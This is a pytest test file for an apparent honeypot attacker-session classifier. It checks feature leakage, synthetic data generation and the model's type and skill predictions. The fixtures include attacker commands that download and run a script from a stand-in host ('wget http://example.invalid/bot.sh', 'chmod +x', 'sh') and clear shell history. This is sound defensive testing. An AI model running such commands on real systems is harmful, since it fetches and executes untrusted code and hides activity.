"""Unit and integration tests for Stage 3: early-session type and skill classification."""

from __future__ import annotations

import json
from pathlib import Path

import numpy as np
import pandas as pd
import pytest

from src.classifier import (
    EarlySessionClassifier,
    MODEL_NAMES,
    evaluate_models_across_k,
    generate_calibrated_synthetic_sessions,
    save_classifier_plots,
)
from src.features import extract_prefix_features


def test_prefix_features_have_zero_post_k_leakage():
    base_row = {
        "session_id": "s1",
        "protocol": "ssh",
        "src_port": 51000,
        "duration_sec": 12.0,
        "num_login_attempts": 1,
        "failed_login_ratio": 0.0,
        "distinct_usernames": 1,
        "login_succeeded": True,
        "num_file_downloads": 0,
        "commands_json": json.dumps(["uname -a", "id", "cd /tmp", "ls"]),
        "command_timestamps_json": json.dumps([1.0, 2.0, 3.0, 4.0]),
    }
    mutated_row = {
        **base_row,
        "duration_sec": 9999.0,  # post-k duration changed
        "num_file_downloads": 5,  # post-k downloads changed
        "commands_json": json.dumps(
            [
                "uname -a",
                "id",
                "cd /tmp",
                "wget http://example.invalid/drop.sh",
                "chmod +x drop.sh",
                "history -c",
            ]
        ),
        "command_timestamps_json": json.dumps([1.0, 2.0, 3.0, 50.0, 60.0, 70.0]),
    }

    df = pd.DataFrame([base_row, mutated_row])
    pref_k3 = extract_prefix_features(df, k=3)
    assert pref_k3.iloc[0].equals(pref_k3.iloc[1])
    assert pref_k3.iloc[0]["prefix_num_commands"] == 3
    assert pref_k3.iloc[0]["prefix_has_download_cmd"] == 0
    assert pref_k3.iloc[0]["prefix_elapsed_sec"] == pytest.approx(3.0)


def test_synthetic_generator_reproducible_and_defensive():
    df1 = generate_calibrated_synthetic_sessions(n_per_archetype=20, seed=42)
    df2 = generate_calibrated_synthetic_sessions(n_per_archetype=20, seed=42)
    pd.testing.assert_frame_equal(df1, df2)
    assert len(df1) == 100
    assert set(df1["skill_bucket"].unique()) == {"low", "medium", "high"}
    # Ensure no non-example URLs appear
    for cmds_str in df1["commands_json"]:
        if "http://" in cmds_str or "https://" in cmds_str:
            assert "example.invalid" in cmds_str


def test_evaluate_models_and_runtime_predictor_and_plots(tmp_path: Path):
    df = generate_calibrated_synthetic_sessions(n_per_archetype=50, seed=42)

    type_res, type_models = evaluate_models_across_k(
        df,
        target_col="reference_archetype",
        task_name="attacker_type",
        dataset_name="unit_test",
        k_values=(3, 5, 10),
        cv_folds=5,
        seed=42,
    )
    skill_res, skill_models = evaluate_models_across_k(
        df,
        target_col="skill_bucket",
        task_name="skill_bucket",
        dataset_name="unit_test",
        k_values=(3, 5, 10),
        cv_folds=5,
        seed=42,
    )

    assert len(type_res) == 3 * len(MODEL_NAMES)
    assert len(skill_res) == 3 * len(MODEL_NAMES)

    # Best model at k=10 should achieve strong macro-F1 and beat or match k=3
    best_k3 = max(e.cv_macro_f1_mean for e in type_res if e.k == 3)
    best_k10 = max(e.cv_macro_f1_mean for e in type_res if e.k == 10)
    assert best_k10 >= best_k3 - 0.02
    assert best_k10 > 0.80

    # Verify confusion matrix dimensions match label count
    for entry in type_res:
        n_cls = len(entry.labels)
        assert np.array(entry.confusion_matrix).shape == (n_cls, n_cls)

    # Test runtime EarlySessionClassifier interface
    runtime_clf = EarlySessionClassifier(
        k=5,
        type_pipeline=type_models[(5, "cart")],
        skill_pipeline=skill_models[(5, "cart")],
    )
    pred = runtime_clf.predict_session(
        {
            "protocol": "telnet",
            "src_port": 44123,
            "num_login_attempts": 1,
            "failed_login_ratio": 0.0,
            "distinct_usernames": 1,
            "login_succeeded": True,
            "commands_json": json.dumps(
                [
                    "cd /tmp",
                    "uname -m",
                    "wget http://example.invalid/bot.sh -O /tmp/bot.sh",
                    "chmod +x /tmp/bot.sh",
                    "sh /tmp/bot.sh",
                ]
            ),
            "command_timestamps_json": json.dumps([1.0, 1.8, 2.5, 3.1, 3.9]),
        }
    )
    assert pred["attacker_type"] in set(df["reference_archetype"].unique())
    assert pred["skill_bucket"] in {"low", "medium", "high"}
    assert sum(pred["type_probabilities"].values()) == pytest.approx(1.0, abs=1e-2)

    plots = save_classifier_plots(type_res, skill_res, tmp_path / "stage3_plots")
    for p in plots.values():
        assert p.exists() and p.stat().st_size > 0
